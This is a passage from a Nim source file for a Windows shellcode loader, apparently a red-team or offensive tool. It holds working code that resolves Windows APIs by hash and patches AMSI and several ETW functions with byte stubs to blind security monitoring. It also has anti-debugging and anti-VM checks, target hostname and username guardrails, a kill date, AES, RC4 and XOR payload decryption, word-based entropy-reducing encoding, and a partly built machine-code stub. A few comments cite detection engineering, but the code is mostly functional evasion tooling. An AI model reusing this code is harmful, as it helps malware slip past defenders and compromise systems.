    hSourceHandle: HANDLE,
    hTargetProcessHandle: HANDLE,
    lpTargetHandle: LPHANDLE,
    dwDesiredAccess: DWORD,
    bInheritHandle: WINBOOL,
    dwOptions: DWORD
  ): WINBOOL {.stdcall.}

# Other Utility Function Types
type
  GetLastErrorFunc* = proc(): DWORD {.stdcall.}

  SleepFunc* = proc(
    dwMilliseconds: DWORD
  ) {.stdcall.}

  FlushInstructionCacheFunc* = proc(
    hProcess: HANDLE,
    lpBaseAddress: LPCVOID,
    dwSize: SIZE_T
  ): WINBOOL {.stdcall.}


#═══════════════════════════════════════════════════════════════
# API HASHING INITIALIZATION
# Runtime API cache, initialization, and convenience getters
#═══════════════════════════════════════════════════════════════

when USE_IAT_HASHING:
  import tables
  import strformat
  # Note: hash_resolver, hash_constants, hash_types are already included in single file
  # No need to import them here - all procs/types/consts are in same namespace

  #═══════════════════════════════════════════════════════════════
  # Global API Cache
  #═══════════════════════════════════════════════════════════════

  var apiCache* {.global.}: Table[uint32, pointer]
  var initialized* {.global.}: bool = false

  #═══════════════════════════════════════════════════════════════
  # Initialization - Pre-resolve Critical APIs
  #═══════════════════════════════════════════════════════════════

  proc initApiHashing*() =
    ## Initialize API hashing by pre-resolving critical APIs
    ## Called at loader startup in executePayload()

    if initialized:
      return  # Already initialized

    when defined(VERBOSE):
      echo "[*] Initializing API hashing..."

    apiCache = initTable[uint32, pointer]()

    # Resolve ONLY essential Memory Management APIs (not all variants)
    when defined(VERBOSE):
      echo "  [*] Resolving essential memory APIs..."

    apiCache[HASH_VirtualAlloc] = resolveApiByHash(HASH_KERNEL32, HASH_VirtualAlloc)
    apiCache[HASH_VirtualProtect] = resolveApiByHash(HASH_KERNEL32, HASH_VirtualProtect)
    apiCache[HASH_CloseHandle] = resolveApiByHash(HASH_KERNEL32, HASH_CloseHandle)
    apiCache[HASH_Sleep] = resolveApiByHash(HASH_KERNEL32, HASH_Sleep)

    # Resolve essential Thread APIs
    when defined(VERBOSE):
      echo "  [*] Resolving thread APIs..."

    apiCache[HASH_CreateThread] = resolveApiByHash(HASH_KERNEL32, HASH_CreateThread)
    apiCache[HASH_WaitForSingleObject] = resolveApiByHash(HASH_KERNEL32, HASH_WaitForSingleObject)

    # Resolve Fiber APIs (only if using fibers)
    when USE_FIBERS or USE_FIBERS_MANUAL:
      when defined(VERBOSE):
        echo "  [*] Resolving fiber APIs..."
      apiCache[HASH_CreateFiber] = resolveApiByHash(HASH_KERNEL32, HASH_CreateFiber)
      apiCache[HASH_ConvertThreadToFiber] = resolveApiByHash(HASH_KERNEL32, HASH_ConvertThreadToFiber)
      apiCache[HASH_SwitchToFiber] = resolveApiByHash(HASH_KERNEL32, HASH_SwitchToFiber)
      apiCache[HASH_DeleteFiber] = resolveApiByHash(HASH_KERNEL32, HASH_DeleteFiber)

    # Resolve Process Hollowing APIs (only if using process hollowing)
    when USE_PROCESS_HOLLOWING:
      when defined(VERBOSE):
        echo "  [*] Resolving process hollowing APIs..."
      apiCache[HASH_NtQueryInformationProcess] = resolveApiByHash(HASH_NTDLL, HASH_NtQueryInformationProcess)

    # Resolve Evasion APIs (only if using AMSI/ETW bypass)
    when USE_AMSI_BYPASS or USE_ETW_BYPASS:
      when defined(VERBOSE):
        echo "  [*] Resolving evasion APIs..."
      when USE_AMSI_BYPASS:
        apiCache[HASH_AmsiScanBuffer] = resolveApiByHash(HASH_AMSI, HASH_AmsiScanBuffer)
      when USE_ETW_BYPASS:
        apiCache[HASH_EtwEventWrite] = resolveApiByHash(HASH_NTDLL, HASH_EtwEventWrite)

    initialized = true

    when defined(VERBOSE):
      echo &"[+] API hashing initialized - Resolved {apiCache.len} essential APIs"
      echo "[+] IAT is clean - APIs resolved dynamically at runtime"

  #═══════════════════════════════════════════════════════════════
  # Convenience Getters - Type-Safe API Access
  #═══════════════════════════════════════════════════════════════

  # Memory Management
  proc getVirtualAlloc*(): VirtualAllocFunc =
    return cast[VirtualAllocFunc](apiCache.getOrDefault(HASH_VirtualAlloc))

  proc getVirtualAllocEx*(): VirtualAllocExFunc =
    return cast[VirtualAllocExFunc](apiCache.getOrDefault(HASH_VirtualAllocEx))

  proc getVirtualFree*(): VirtualFreeFunc =
    return cast[VirtualFreeFunc](apiCache.getOrDefault(HASH_VirtualFree))

  proc getVirtualProtect*(): VirtualProtectFunc =
    return cast[VirtualProtectFunc](apiCache.getOrDefault(HASH_VirtualProtect))

  proc getVirtualProtectEx*(): VirtualProtectExFunc =
    return cast[VirtualProtectExFunc](apiCache.getOrDefault(HASH_VirtualProtectEx))

  proc getVirtualQuery*(): VirtualQueryFunc =
    return cast[VirtualQueryFunc](apiCache.getOrDefault(HASH_VirtualQuery))

  proc getVirtualQueryEx*(): VirtualQueryExFunc =
    return cast[VirtualQueryExFunc](apiCache.getOrDefault(HASH_VirtualQueryEx))

  # Process/Thread
  proc getCreateThread*(): CreateThreadFunc =
    return cast[CreateThreadFunc](apiCache.getOrDefault(HASH_CreateThread))

  proc getCreateRemoteThread*(): CreateRemoteThreadFunc =
    return cast[CreateRemoteThreadFunc](apiCache.getOrDefault(HASH_CreateRemoteThread))

  proc getOpenProcess*(): OpenProcessFunc =
    return cast[OpenProcessFunc](apiCache.getOrDefault(HASH_OpenProcess))

  proc getOpenThread*(): OpenThreadFunc =
    return cast[OpenThreadFunc](apiCache.getOrDefault(HASH_OpenThread))

  proc getTerminateProcess*(): TerminateProcessFunc =
    return cast[TerminateProcessFunc](apiCache.getOrDefault(HASH_TerminateProcess))

  proc getTerminateThread*(): TerminateThreadFunc =
    return cast[TerminateThreadFunc](apiCache.getOrDefault(HASH_TerminateThread))

  proc getSuspendThread*(): SuspendThreadFunc =
    return cast[SuspendThreadFunc](apiCache.getOrDefault(HASH_SuspendThread))

  proc getResumeThread*(): ResumeThreadFunc =
    return cast[ResumeThreadFunc](apiCache.getOrDefault(HASH_ResumeThread))

  proc getGetThreadContext*(): GetThreadContextFunc =
    return cast[GetThreadContextFunc](apiCache.getOrDefault(HASH_GetThreadContext))

  proc getSetThreadContext*(): SetThreadContextFunc =
    return cast[SetThreadContextFunc](apiCache.getOrDefault(HASH_SetThreadContext))

  proc getQueueUserAPC*(): QueueUserAPCFunc =
    return cast[QueueUserAPCFunc](apiCache.getOrDefault(HASH_QueueUserAPC))

  proc getWaitForSingleObject*(): WaitForSingleObjectFunc =
    return cast[WaitForSingleObjectFunc](apiCache.getOrDefault(HASH_WaitForSingleObject))

  proc getCreateProcessA*(): CreateProcessAFunc =
    return cast[CreateProcessAFunc](apiCache.getOrDefault(HASH_CreateProcessA))

  # Dynamic Loading
  proc getLoadLibraryA*(): LoadLibraryAFunc =
    return cast[LoadLibraryAFunc](apiCache.getOrDefault(HASH_LoadLibraryA))

  proc getLoadLibraryW*(): LoadLibraryWFunc =
    return cast[LoadLibraryWFunc](apiCache.getOrDefault(HASH_LoadLibraryW))

  proc getGetProcAddress*(): GetProcAddressFunc =
    return cast[GetProcAddressFunc](apiCache.getOrDefault(HASH_GetProcAddress))

  proc getGetModuleHandleA*(): GetModuleHandleAFunc =
    return cast[GetModuleHandleAFunc](apiCache.getOrDefault(HASH_GetModuleHandleA))

  proc getGetModuleHandleW*(): GetModuleHandleWFunc =
    return cast[GetModuleHandleWFunc](apiCache.getOrDefault(HASH_GetModuleHandleW))

  proc getFreeLibrary*(): FreeLibraryFunc =
    return cast[FreeLibraryFunc](apiCache.getOrDefault(HASH_FreeLibrary))

  # Memory Operations
  proc getWriteProcessMemory*(): WriteProcessMemoryFunc =
    return cast[WriteProcessMemoryFunc](apiCache.getOrDefault(HASH_WriteProcessMemory))

  proc getReadProcessMemory*(): ReadProcessMemoryFunc =
    return cast[ReadProcessMemoryFunc](apiCache.getOrDefault(HASH_ReadProcessMemory))

  proc getRtlMoveMemory*(): RtlMoveMemoryFunc =
    return cast[RtlMoveMemoryFunc](apiCache.getOrDefault(HASH_RtlMoveMemory))

  proc getRtlCopyMemory*(): RtlCopyMemoryFunc =
    return cast[RtlCopyMemoryFunc](apiCache.getOrDefault(HASH_RtlCopyMemory))

  proc getRtlZeroMemory*(): RtlZeroMemoryFunc =
    return cast[RtlZeroMemoryFunc](apiCache.getOrDefault(HASH_RtlZeroMemory))

  # Fibers
  proc getCreateFiber*(): CreateFiberFunc =
    return cast[CreateFiberFunc](apiCache.getOrDefault(HASH_CreateFiber))

  proc getConvertThreadToFiber*(): ConvertThreadToFiberFunc =
    return cast[ConvertThreadToFiberFunc](apiCache.getOrDefault(HASH_ConvertThreadToFiber))

  proc getSwitchToFiber*(): SwitchToFiberFunc =
    return cast[SwitchToFiberFunc](apiCache.getOrDefault(HASH_SwitchToFiber))

  proc getDeleteFiber*(): DeleteFiberFunc =
    return cast[DeleteFiberFunc](apiCache.getOrDefault(HASH_DeleteFiber))

  # Debugging
  proc getIsDebuggerPresent*(): IsDebuggerPresentFunc =
    return cast[IsDebuggerPresentFunc](apiCache.getOrDefault(HASH_IsDebuggerPresent))

  proc getCheckRemoteDebuggerPresent*(): CheckRemoteDebuggerPresentFunc =
    return cast[CheckRemoteDebuggerPresentFunc](apiCache.getOrDefault(HASH_CheckRemoteDebuggerPresent))

  # Handle/Object
  proc getCloseHandle*(): CloseHandleFunc =
    return cast[CloseHandleFunc](apiCache.getOrDefault(HASH_CloseHandle))

  proc getDuplicateHandle*(): DuplicateHandleFunc =
    return cast[DuplicateHandleFunc](apiCache.getOrDefault(HASH_DuplicateHandle))

  # Utilities
  proc getGetLastError*(): GetLastErrorFunc =
    return cast[GetLastErrorFunc](apiCache.getOrDefault(HASH_GetLastError))

  proc getSleep*(): SleepFunc =
    return cast[SleepFunc](apiCache.getOrDefault(HASH_Sleep))

  proc getFlushInstructionCache*(): FlushInstructionCacheFunc =
    return cast[FlushInstructionCacheFunc](apiCache.getOrDefault(HASH_FlushInstructionCache))

  # Evasion (AMSI, ETW) - return raw pointers for patching
  proc getAmsiScanBuffer*(): pointer =
    return apiCache.getOrDefault(HASH_AmsiScanBuffer)

  proc getEtwEventWrite*(): pointer =
    return apiCache.getOrDefault(HASH_EtwEventWrite)

  # Query/Information APIs - return raw pointers for casting
  proc getNtQueryInformationProcess*(): pointer =
    return apiCache.getOrDefault(HASH_NtQueryInformationProcess)

else:
  # When IAT hashing is disabled, provide stub
  proc initApiHashing*() = discard


#═══════════════════════════════════════════════════════════════
# EVASION TECHNIQUES
#═══════════════════════════════════════════════════════════════

when USE_AMSI_BYPASS:
  proc patchAmsi(): bool =
    when defined(iatHashing):
      let target = getAmsiScanBuffer()
      if target == nil: return false
    else:
      let amsi = LoadLibraryA("amsi.dll")
      if amsi == 0: return false
      let target = GetProcAddress(amsi, "AmsiScanBuffer")
      if target == nil: return false

    var patch: array[6, byte] = [0xB8'u8, 0x57, 0x00, 0x07, 0x80, 0xC3]
    var oldProtect: DWORD

    if VirtualProtect(target, 6, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 6)
    var dummy: DWORD
    discard VirtualProtect(target, 6, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] AMSI patched"
    return true

when USE_ETW_BYPASS:
  proc patchEtw(): bool =
    ## Patches EtwEventWrite with xor eax, eax; ret (return 0 = success)
    when defined(iatHashing):
      let target = getEtwEventWrite()
      if target == nil: return false
    else:
      let ntdll = GetModuleHandleA("ntdll.dll")
      if ntdll == 0: return false
      let target = GetProcAddress(ntdll, "EtwEventWrite")
      if target == nil: return false

    var patch: array[3, byte] = [0x33'u8, 0xC0, 0xC3]  # xor eax, eax; ret
    var oldProtect: DWORD

    if VirtualProtect(target, 3, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 3)
    var dummy: DWORD
    discard VirtualProtect(target, 3, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (EtwEventWrite)"
    return true

#───────────────────────────────────────────────────────────────
# EXTENDED ETW BYPASSES - For detection engineering
#───────────────────────────────────────────────────────────────

when USE_ETW_FULL_PATCH:
  proc patchEtwFull(): bool =
    ## Patches EtwEventWriteFull - additional ETW function used by some providers
    ## Some security products use EtwEventWriteFull instead of EtwEventWrite
    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return false

    let target = GetProcAddress(ntdll, "EtwEventWriteFull")
    if target == nil:
      when defined(VERBOSE):
        echo "[!] EtwEventWriteFull not found (may not exist on this Windows version)"
      return false

    var patch: array[3, byte] = [0x33'u8, 0xC0, 0xC3]  # xor eax, eax; ret
    var oldProtect: DWORD

    if VirtualProtect(target, 3, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 3)
    var dummy: DWORD
    discard VirtualProtect(target, 3, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (EtwEventWriteFull)"
    return true

when USE_ETW_TI_DISABLE:
  proc patchNtTraceEvent(): bool =
    ## Patches NtTraceEvent - lower level syscall beneath EtwEventWrite
    ## This is the syscall that EtwEventWrite eventually calls
    ## Patching this provides a more fundamental ETW blind spot
    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return false

    let target = GetProcAddress(ntdll, "NtTraceEvent")
    if target == nil:
      when defined(VERBOSE):
        echo "[!] NtTraceEvent not found"
      return false

    # Patch with: xor eax, eax; ret (return STATUS_SUCCESS)
    var patch: array[3, byte] = [0x33'u8, 0xC0, 0xC3]
    var oldProtect: DWORD

    if VirtualProtect(target, 3, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 3)
    var dummy: DWORD
    discard VirtualProtect(target, 3, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (NtTraceEvent - syscall level)"
    return true

  proc patchEtwNotificationRegister(): bool =
    ## Patches EtwNotificationRegister - prevents new ETW callbacks from registering
    ## This blocks security tools from setting up new ETW listeners
    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return false

    let target = GetProcAddress(ntdll, "EtwNotificationRegister")
    if target == nil:
      when defined(VERBOSE):
        echo "[!] EtwNotificationRegister not found"
      return false

    # Patch with: mov eax, 0; ret (return success but do nothing)
    var patch: array[6, byte] = [0xB8'u8, 0x00, 0x00, 0x00, 0x00, 0xC3]  # mov eax, 0; ret
    var oldProtect: DWORD

    if VirtualProtect(target, 6, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 6)
    var dummy: DWORD
    discard VirtualProtect(target, 6, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (EtwNotificationRegister)"
    return true

when USE_TRACE_BLIND:
  proc blindTraceSession(sessionName: string): bool =
    ## Attempts to stop a specific ETW trace session
    ## Common security-relevant sessions:
    ## - "Circular Kernel Context Logger"
    ## - "NT Kernel Logger"
    ## - Defender/EDR specific session names
    when defined(VERBOSE):
      echo &"[*] Attempting to blind trace session: {sessionName}"

    # This is a simplified approach - full implementation would use:
    # 1. NtQuerySystemInformation to enumerate sessions
    # 2. ControlTraceW/NtControlTrace to stop sessions
    #
    # For purple team detection engineering, the simpler approach is to
    # patch the ETW functions themselves rather than enumerate/stop sessions

    when defined(VERBOSE):
      echo "[*] Trace session blinding uses ETW function patching approach"
    return true

  proc patchEtwEventWriteEx(): bool =
    ## Patches EtwEventWriteEx - extended version with additional parameters
    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return false

    let target = GetProcAddress(ntdll, "EtwEventWriteEx")
    if target == nil:
      when defined(VERBOSE):
        echo "[!] EtwEventWriteEx not found (may not exist on this Windows version)"
      return false

    var patch: array[3, byte] = [0x33'u8, 0xC0, 0xC3]  # xor eax, eax; ret
    var oldProtect: DWORD

    if VirtualProtect(target, 3, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 3)
    var dummy: DWORD
    discard VirtualProtect(target, 3, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (EtwEventWriteEx)"
    return true

  proc patchEtwEventWriteTransfer(): bool =
    ## Patches EtwEventWriteTransfer - used for activity correlation
    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return false

    let target = GetProcAddress(ntdll, "EtwEventWriteTransfer")
    if target == nil:
      when defined(VERBOSE):
        echo "[!] EtwEventWriteTransfer not found"
      return false

    var patch: array[3, byte] = [0x33'u8, 0xC0, 0xC3]  # xor eax, eax; ret
    var oldProtect: DWORD

    if VirtualProtect(target, 3, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 3)
    var dummy: DWORD
    discard VirtualProtect(target, 3, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (EtwEventWriteTransfer)"
    return true

when USE_API_HAMMER:
  proc apiHammer(iterations: int) =
    var st: SYSTEMTIME
    for i in 0..<iterations:
      case i mod 4:
      of 0: GetSystemTime(addr st)
      of 1: discard GetCurrentProcessId()
      of 2: discard GetTickCount()
      of 3: discard GetTickCount64()
      else: discard

  proc obfuscatedSleep(ms: DWORD) =
    let start = GetTickCount()
    var elapsed: DWORD = 0
    while elapsed < ms:
      apiHammer(50)
      Sleep(10)
      elapsed = GetTickCount() - start

when USE_ANTI_DEBUG:
  proc checkDebugger(): bool =
    when defined(VERBOSE):
      echo "[*] Anti-Debug: Running debugger detection checks..."

    # Technique 1: IsDebuggerPresent
    when defined(VERBOSE):
      echo "[*] Anti-Debug: Checking IsDebuggerPresent..."
    if IsDebuggerPresent() != 0:
      when defined(VERBOSE):
        echo "[!] Debugger detected: IsDebuggerPresent"
      return true
    when defined(VERBOSE):
      echo "[+] Anti-Debug: IsDebuggerPresent check passed"

    # Technique 2: CheckRemoteDebuggerPresent
    when defined(VERBOSE):
      echo "[*] Anti-Debug: Checking for remote debugger..."
    var debuggerPresent: WINBOOL = 0
    if CheckRemoteDebuggerPresent(GetCurrentProcess(), addr debuggerPresent) != 0:
      if debuggerPresent != 0:
        when defined(VERBOSE):
          echo "[!] Remote debugger detected"
        return true
    when defined(VERBOSE):
      echo "[+] Anti-Debug: Remote debugger check passed"

    # Technique 3: NtGlobalFlag (PEB detection) - DISABLED due to compiler issues
    # TODO: Re-enable with proper intrinsic support
    # when sizeof(pointer) == 8:
    #   var ntGlobalFlag: DWORD
    #   {.emit: """
    #   #ifdef _WIN64
    #   unsigned char* peb = (unsigned char*)__readgsqword(0x60);
    #   `ntGlobalFlag` = *(unsigned long*)(peb + 0xBC);
    #   #endif
    #   """.}
    #   if (ntGlobalFlag and 0x70) != 0:
    #     when defined(VERBOSE):
    #       echo "[!] Debugger detected: NtGlobalFlag"
    #     return true

    # Technique 3: Timing check (debugger slows execution)
    when defined(VERBOSE):
      echo "[*] Anti-Debug: Running timing check..."
    let start = GetTickCount()
    for i in 0..1000:
      discard
    let elapsed = GetTickCount() - start
    if elapsed > 50:  # Should complete in <5ms normally
      when defined(VERBOSE):
        echo &"[!] Debugger detected: Timing anomaly ({elapsed}ms)"
      return true
    when defined(VERBOSE):
      echo &"[+] Anti-Debug: Timing check passed ({elapsed}ms)"

    when defined(VERBOSE):
      echo "[+] Anti-Debug: All checks passed - no debugger detected"
    return false

when USE_ANTI_VM:
  proc checkVirtualMachine(): bool =
    when defined(VERBOSE):
      echo "[*] Anti-VM: Running virtual machine detection checks..."

    # Technique 1: Check for VM artifacts in registry/files
    # Common VM indicators
    # TODO: Implement registry/file checks

    # Technique 2: Check for VM-specific processes
    # VMware: vmtoolsd.exe, vmware.exe
    # VirtualBox: VBoxService.exe, VBoxTray.exe
    # Hyper-V: vmms.exe, vmwp.exe
    # TODO: Implement process enumeration checks

    # Technique 3: CPUID check for hypervisor bit
    # CPUID leaf 0x1, ECX bit 31 = hypervisor present
    when defined(VERBOSE):
      echo "[*] Anti-VM: Checking CPUID hypervisor bit..."
    var cpuidResult: array[4, int32]
    {.emit: """
    #ifdef _WIN64
    int cpuInfo[4];
    __cpuid(cpuInfo, 1);
    `cpuidResult`[0] = cpuInfo[0];
    `cpuidResult`[1] = cpuInfo[1];
    `cpuidResult`[2] = cpuInfo[2];
    `cpuidResult`[3] = cpuInfo[3];
    #endif
    """.}

    # Check bit 31 of ECX (index 2)
    if (cpuidResult[2] and 0x80000000'i32) != 0:
      when defined(VERBOSE):
        echo "[!] VM detected: Hypervisor bit set (CPUID.1:ECX[31])"
      return true
    when defined(VERBOSE):
      echo "[+] Anti-VM: CPUID hypervisor bit check passed"

    # Technique 4: Check CPU core count (VMs often have fewer cores)
    when defined(VERBOSE):
      echo "[*] Anti-VM: Checking CPU core count..."
    var sysInfo: SYSTEM_INFO
    GetSystemInfo(addr sysInfo)
    when defined(VERBOSE):
      echo &"[*] Anti-VM: Detected {sysInfo.dwNumberOfProcessors} CPU cores"
    if sysInfo.dwNumberOfProcessors < 2:
      when defined(VERBOSE):
        echo &"[!] VM suspected: Only {sysInfo.dwNumberOfProcessors} CPU cores"
      return true
    when defined(VERBOSE):
      echo "[+] Anti-VM: CPU core count check passed"

    # Technique 5: Check for VM vendor strings via CPUID
    when defined(VERBOSE):
      echo "[*] Anti-VM: Checking hypervisor vendor string..."
    var vendor: array[13, char]
    {.emit: """
    #ifdef _WIN64
    int cpuInfo2[4];
    __cpuid(cpuInfo2, 0x40000000);
    memcpy(`vendor`, &cpuInfo2[1], 4);
    memcpy(`vendor` + 4, &cpuInfo2[2], 4);
    memcpy(`vendor` + 8, &cpuInfo2[3], 4);
    `vendor`[12] = 0;
    #endif
    """.}

    let vendorStr = $cast[cstring](addr vendor)
    when defined(VERBOSE):
      if vendorStr.len > 0:
        echo &"[*] Anti-VM: Hypervisor vendor: '{vendorStr}'"
      else:
        echo "[*] Anti-VM: No hypervisor vendor string detected"
    # Common hypervisor signatures
    if vendorStr.contains("VMware") or vendorStr.contains("VBoxVBox") or
       vendorStr.contains("Microsoft Hv") or vendorStr.contains("KVMKVMKVM"):
      when defined(VERBOSE):
        echo &"[!] VM detected: Hypervisor vendor '{vendorStr}'"
      return true
    when defined(VERBOSE):
      echo "[+] Anti-VM: Hypervisor vendor check passed"

    # Technique 6: Check physical memory size (VMs typically have less)
    when defined(VERBOSE):
      echo "[*] Anti-VM: Checking physical memory size..."
    var memStatus: MEMORYSTATUSEX
    memStatus.dwLength = DWORD(sizeof(MEMORYSTATUSEX))
    if GlobalMemoryStatusEx(addr memStatus) != 0:
      let totalMemGB = memStatus.ullTotalPhys div (1024 * 1024 * 1024)
      when defined(VERBOSE):
        echo &"[*] Anti-VM: Detected {totalMemGB}GB total RAM"
      if totalMemGB < 2:
        when defined(VERBOSE):
          echo &"[!] VM suspected: Only {totalMemGB}GB RAM"
        return true
      when defined(VERBOSE):
        echo "[+] Anti-VM: Physical memory check passed"

    when defined(VERBOSE):
      echo "[+] Anti-VM: All checks passed - no virtual machine detected"
    return false

when USE_GUARDRAILS:
  proc checkGuardrails(): bool =
    when defined(LOADER):
      if TARGET_HOSTNAME != "":
        var computerName: array[MAX_COMPUTERNAME_LENGTH + 1, char]
        var size: DWORD = MAX_COMPUTERNAME_LENGTH + 1
        if GetComputerNameA(cast[LPSTR](addr computerName), addr size) != 0:
          let hostname = ($cast[cstring](addr computerName)).toLowerAscii()
          if hostname != TARGET_HOSTNAME.toLowerAscii():
            when defined(VERBOSE):
              echo &"[!] Hostname mismatch: {hostname} != {TARGET_HOSTNAME}"
            return false

      if TARGET_USERNAME != "":
        var userName: array[256, char]
        var size: DWORD = 256
        if GetUserNameA(cast[LPSTR](addr userName), addr size) != 0:
          let username = ($cast[cstring](addr userName)).toLowerAscii()
          if username != TARGET_USERNAME.toLowerAscii():
            when defined(VERBOSE):
              echo &"[!] Username mismatch: {username} != {TARGET_USERNAME}"
            return false

    return true

when USE_KILL_DATE:
  proc checkKillDate(): bool =
    when defined(LOADER):
      if KILL_DATE != "":
        try:
          let killDate = parse(KILL_DATE, "yyyy-MM-dd")
          if now() > killDate:
            when defined(VERBOSE):
              echo "[!] Payload expired"
            return false
        except:
          return false
    return true



#═══════════════════════════════════════════════════════════════
# CRYPTO (AES-256-CTR)
#═══════════════════════════════════════════════════════════════

proc aesDecrypt(encrypted: seq[byte], key: array[32, byte], iv: array[16, byte]): seq[byte] =
  var ctx: CTR[aes256]
  ctx.init(key, iv)
  result = newSeq[byte](encrypted.len)
  ctx.decrypt(encrypted, result)
  ctx.clear()

proc aesEncrypt(data: seq[byte], key: array[32, byte], iv: array[16, byte]): seq[byte] =
  var ctx: CTR[aes256]
  ctx.init(key, iv)
  result = newSeq[byte](data.len)
  ctx.encrypt(data, result)
  ctx.clear()

#═══════════════════════════════════════════════════════════════
# RC4 ENCRYPTION/DECRYPTION (for shellcode)
#═══════════════════════════════════════════════════════════════

proc rc4Encrypt(data: seq[byte], key: seq[byte]): seq[byte] =
  # RC4 stream cipher - same function for encrypt/decrypt
  var s: array[256, byte]
  var i, j: int = 0

  # Key-scheduling algorithm (KSA)
  for i in 0..255:
    s[i] = byte(i)

  j = 0
  for i in 0..255:
    j = (j + int(s[i]) + int(key[i mod key.len])) mod 256
    swap(s[i], s[j])

  # Pseudo-random generation algorithm (PRGA)
  result = newSeq[byte](data.len)
  i = 0
  j = 0
  for k in 0..<data.len:
    i = (i + 1) mod 256
    j = (j + int(s[i])) mod 256
    swap(s[i], s[j])
    let t = (int(s[i]) + int(s[j])) mod 256
    result[k] = data[k] xor s[t]

proc rc4Decrypt(data: seq[byte], key: seq[byte]): seq[byte] =
  # RC4 is symmetric
  result = rc4Encrypt(data, key)

#═══════════════════════════════════════════════════════════════
# XOR ENCRYPTION/DECRYPTION (for shellcode - different from Caro-Kann)
#═══════════════════════════════════════════════════════════════

proc xorShellcodeEncrypt(data: seq[byte], key: seq[byte]): seq[byte] =
  # Simple XOR cipher with multi-byte key
  result = newSeq[byte](data.len)
  for i in 0..<data.len:
    result[i] = data[i] xor key[i mod key.len]

proc xorShellcodeDecrypt(data: seq[byte], key: seq[byte]): seq[byte] =
  # XOR is symmetric
  result = xorShellcodeEncrypt(data, key)

#═══════════════════════════════════════════════════════════════
# XOR ENCRYPTION/DECRYPTION (for Caro-Kann with uint32 key)
#═══════════════════════════════════════════════════════════════

proc xorEncrypt(data: seq[byte], key: uint32): seq[byte] =
  # XOR cipher with uint32 key (used by Caro-Kann)
  # Rotates through the 4 bytes of the key
  result = newSeq[byte](data.len)
  for i in 0..<data.len:
    result[i] = data[i] xor byte((key shr ((i mod 4) * 8)) and 0xFF)

proc xorDecrypt(data: seq[byte], key: uint32): seq[byte] =
  # XOR is symmetric
  result = xorEncrypt(data, key)

#═══════════════════════════════════════════════════════════════
# WORD ENCODING (for shellcode entropy reduction)
#═══════════════════════════════════════════════════════════════

# 16 words for nibble encoding (0x0 to 0xF)
# Each byte encoded as 2 words: high nibble + low nibble
# This is lossless and only needs 16 words
const WORD_LIST = [
  "the", "be", "to", "of", "and", "a", "in", "that",
  "have", "it", "for", "not", "on", "with", "he", "as"
]

proc wordEncode(data: seq[byte]): string =
  # Encode bytes as English words using nibble encoding
  # Each byte = 2 words (high nibble + low nibble)
  var words: seq[string] = @[]
  for b in data:
    let highNibble = (b shr 4) and 0x0F  # Upper 4 bits
    let lowNibble = b and 0x0F            # Lower 4 bits
    words.add(WORD_LIST[highNibble])
    words.add(WORD_LIST[lowNibble])
  result = words.join(" ")

proc wordDecode(encoded: string): seq[byte] =
  # Decode English words back to bytes using nibble encoding
  let words = encoded.split(" ")
  result = newSeq[byte](words.len div 2)

  var byteIdx = 0
  var i = 0
  while i < words.len - 1:
    # Find high nibble
    var highNibble: byte = 0
    for j, w in WORD_LIST:
      if w == words[i]:
        highNibble = byte(j)
        break

    # Find low nibble
    var lowNibble: byte = 0
    for j, w in WORD_LIST:
      if w == words[i + 1]:
        lowNibble = byte(j)
        break

    # Combine nibbles into byte
    result[byteIdx] = (highNibble shl 4) or lowNibble
    inc byteIdx
    i += 2

proc generateRandomBytes(size: int): seq[byte] =
  result = newSeq[byte](size)
  for i in 0..<size:
    result[i] = byte(rand(255))

# XOR encryption/decryption (for Caro-Kann - different from shellcode XOR above)
when USE_CARO_KANN:
  # Stub generator for Caro-Kann (used by both static and XOR modes)
  proc generateSimpleStub(): seq[byte] =
    ## Generate stub with NtProtectVirtualMemory to change RW->RX before execution
    ## Based on static decryptprotect.bin implementation
    result = @[]

    # Prologue (fiber entry point with extra stack space for locals)
    result.add 0x57'u8  # push rdi
    result.add 0x48'u8; result.add 0x89'u8; result.add 0xE7'u8  # mov rdi, rsp
    result.add 0x48'u8; result.add 0x83'u8; result.add 0xE4'u8; result.add 0xF0'u8  # and rsp, -16
    result.add 0x48'u8; result.add 0x83'u8; result.add 0xEC'u8; result.add 0x60'u8  # sub rsp, 0x60

    # Sleep before decryption (like static stub does)
    # Load Sleep function address (Egg 6: 0x22 x 8)
    # mov r14, Sleep_addr
    result.add 0x49'u8; result.add 0xBE'u8
    for i in 0..7: result.add 0x22'u8  # Egg 6 marker
    # mov ecx, 10000 (0x2710 ms = 10 seconds)
    result.add 0xB9'u8
    result.add 0x10'u8; result.add 0x27'u8; result.add 0x00'u8; result.add 0x00'u8
    # call r14
    result.add 0x41'u8; result.add 0xFF'u8; result.add 0xD6'u8

    # mov rbx, shellcode_addr (Egg 1: 0x88 x 6)
    result.add 0x48'u8; result.add 0xBB'u8
    for i in 0..5: result.add 0x88'u8
    result.add 0x00'u8; result.add 0x00'u8

    # Save original base address BEFORE XOR loop modifies rbx
    # mov [rsp+0x40], rbx
    result.add 0x48'u8; result.add 0x89'u8; result.add 0x5C'u8; result.add 0x24'u8; result.add 0x40'u8

